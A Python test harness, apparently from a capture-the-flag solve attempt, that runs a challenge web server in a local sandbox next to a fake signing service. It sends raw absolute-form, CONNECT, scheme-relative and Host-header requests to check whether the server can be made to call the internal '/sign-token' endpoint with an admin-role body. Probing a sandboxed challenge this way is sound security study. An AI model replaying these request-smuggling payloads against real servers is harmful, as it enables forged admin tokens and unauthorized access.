#!/usr/bin/env python3
from __future__ import annotations

from pathlib import Path
import http.server
import json
import os
import shutil
import socket
import socketserver
import subprocess
import threading
import time


ATTEMPT = Path(__file__).resolve().parent
CHAL = ATTEMPT.parents[1]
DIST = ATTEMPT / "work" / "dist-extract" / "dist"
OUT = ATTEMPT / "http_absolute_form_probe_sandbox"
RUNTIME = OUT / "runtime"
WEB_PORT = 18129
SIGNER_PORT = 9100


class ThreadingHTTPServer(socketserver.ThreadingMixIn, http.server.HTTPServer):
    daemon_threads = True
    allow_reuse_address = True


def copy_runtime():
    if OUT.exists():
        shutil.rmtree(OUT)
    for sub in ["data", "config", "logs", "uploads", "run"]:
        (RUNTIME / sub).mkdir(parents=True, exist_ok=True)
    seed = CHAL / "solve" / "attempt-codex-03" / "docker_runtime_samples" / "run-0"
    for rel in [
        "data/whcms.sqlite",
        "data/admin-note.txt",
        "config/uov_meta.json",
        "config/uov_public.bin",
        "logs/uov-selftest.log",
        "run/uov_private.json",
        "run/signer_secret",
    ]:
        shutil.copy2(seed / rel, RUNTIME / rel)
    for p in OUT.rglob("*"):
        try:
            os.chmod(p, 0o777 if p.is_dir() else 0o666)
        except OSError:
            pass


def start_fake_signer(log):
    class Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            self._record()

        def do_POST(self):
            self._record()

        def do_CONNECT(self):
            self._record()

        def _record(self):
            n = int(self.headers.get("content-length", "0") or "0")
            body = self.rfile.read(n) if n else b""
            log.append(
                {
                    "method": self.command,
                    "path": self.path,
                    "headers": dict(self.headers),
                    "body": body.decode("utf-8", "replace"),
                }
            )
            data = b'{"token":"FAKE.SIGNER.TOKEN"}'
            self.send_response(200)
            self.send_header("content-type", "application/json")
            self.send_header("content-length", str(len(data)))
            self.end_headers()
            self.wfile.write(data)

        def log_message(self, *_args):
            return

    srv = ThreadingHTTPServer(("127.0.0.1", SIGNER_PORT), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def start_web():
    for rel in ["whcms-web", "whcms-signer", "whcms-init", "whws"]:
        try:
            os.chmod(DIST / "bin" / rel, 0o755)
        except OSError:
            pass
    env = os.environ.copy()
    env.update(
        {
            "APP_ROOT": str(DIST),
            "DATA_DIR": str(RUNTIME / "data"),
            "CONFIG_DIR": str(RUNTIME / "config"),
            "LOG_DIR": str(RUNTIME / "logs"),
            "UPLOAD_DIR": str(RUNTIME / "uploads"),
            "DB_PATH": str(RUNTIME / "data" / "whcms.sqlite"),
            "PUBLIC_KEY_PATH": str(RUNTIME / "config" / "uov_public.bin"),
            "PRIVATE_KEY_PATH": str(RUNTIME / "run" / "uov_private.json"),
            "SIGNER_SECRET_PATH": str(RUNTIME / "run" / "signer_secret"),
            "SIGNER_URL": f"http://127.0.0.1:{SIGNER_PORT}",
            "HTTP_PORT": str(WEB_PORT),
            "SIGNER_PORT": str(SIGNER_PORT),
            "WS_SOCKET_PATH": str(RUNTIME / "run" / "whws.sock"),
        }
    )
    proc = subprocess.Popen(
        [str(DIST / "bin" / "whcms-web")],
        cwd=str(DIST),
        env=env,
        stdout=(OUT / "web.stdout").open("wb"),
        stderr=(OUT / "web.stderr").open("wb"),
    )
    for _ in range(80):
        if proc.poll() is not None:
            raise RuntimeError("web exited early")
        try:
            with socket.create_connection(("127.0.0.1", WEB_PORT), timeout=0.25) as s:
                s.sendall(b"GET / HTTP/1.1\r\nHost: local\r\nConnection: close\r\n\r\n")
                if s.recv(64).startswith(b"HTTP/"):
                    return proc
        except OSError:
            pass
        time.sleep(0.25)
    raise RuntimeError("web not ready")


def raw_request(label: str, request: bytes):
    with socket.create_connection(("127.0.0.1", WEB_PORT), timeout=3) as s:
        s.settimeout(1)
        s.sendall(request)
        chunks = []
        while True:
            try:
                chunk = s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
            if sum(len(c) for c in chunks) > 32768:
                break
    raw = b"".join(chunks)
    return {
        "label": label,
        "request_prefix": request[:300].decode("utf-8", "replace"),
        "response_prefix": raw[:1000].decode("utf-8", "replace"),
        "response_len": len(raw),
    }


def main():
    copy_runtime()
    signer_log = []
    signer = start_fake_signer(signer_log)
    web = None
    try:
        web = start_web()
        body = b'{"username":"whale","role":"admin"}'
        cases = [
            (
                "absolute_get_sign_token",
                b"GET http://127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n",
            ),
            (
                "absolute_post_sign_token",
                b"POST http://127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nContent-Type: application/json\r\nContent-Length: "
                + str(len(body)).encode()
                + b"\r\nConnection: close\r\n\r\n"
                + body,
            ),
            (
                "connect_signer",
                b"CONNECT 127.0.0.1:9100 HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nConnection: close\r\n\r\n",
            ),
            (
                "scheme_relative_signer",
                b"GET //127.0.0.1:9100/sign-token HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n",
            ),
            (
                "host_signer_path_sign_token",
                b"POST /sign-token HTTP/1.1\r\nHost: 127.0.0.1:9100\r\nContent-Type: application/json\r\nContent-Length: "
                + str(len(body)).encode()
                + b"\r\nConnection: close\r\n\r\n"
                + body,
            ),
            (
                "absolute_dashboard",
                f"GET http://127.0.0.1:{WEB_PORT}/dashboard HTTP/1.1\r\nHost: victim\r\nConnection: close\r\n\r\n".encode(),
            ),
        ]
        results = []
        for label, req in cases:
            before = len(signer_log)
            resp = raw_request(label, req)
            resp["new_signer_calls"] = signer_log[before:]
            results.append(resp)
    finally:
        if web and web.poll() is None:
            web.terminate()
            try:
                web.wait(timeout=3)
            except subprocess.TimeoutExpired:
                web.kill()
        signer.shutdown()
    summary = {
        "case_count": len(results),
        "signer_call_count": len(signer_log),
        "labels_with_signer_calls": [r["label"] for r in results if r["new_signer_calls"]],
        "statuses": {
            r["label"]: r["response_prefix"].splitlines()[0] if r["response_prefix"] else ""
            for r in results
        },
    }
    (OUT / "report.json").write_text(json.dumps({"summary": summary, "results": results, "signer_log": signer_log}, indent=2) + "\n")
    (OUT / "summary.json").write_text(json.dumps(summary, indent=2) + "\n")
    print(json.dumps(summary, indent=2))


if __name__ == "__main__":
    main()
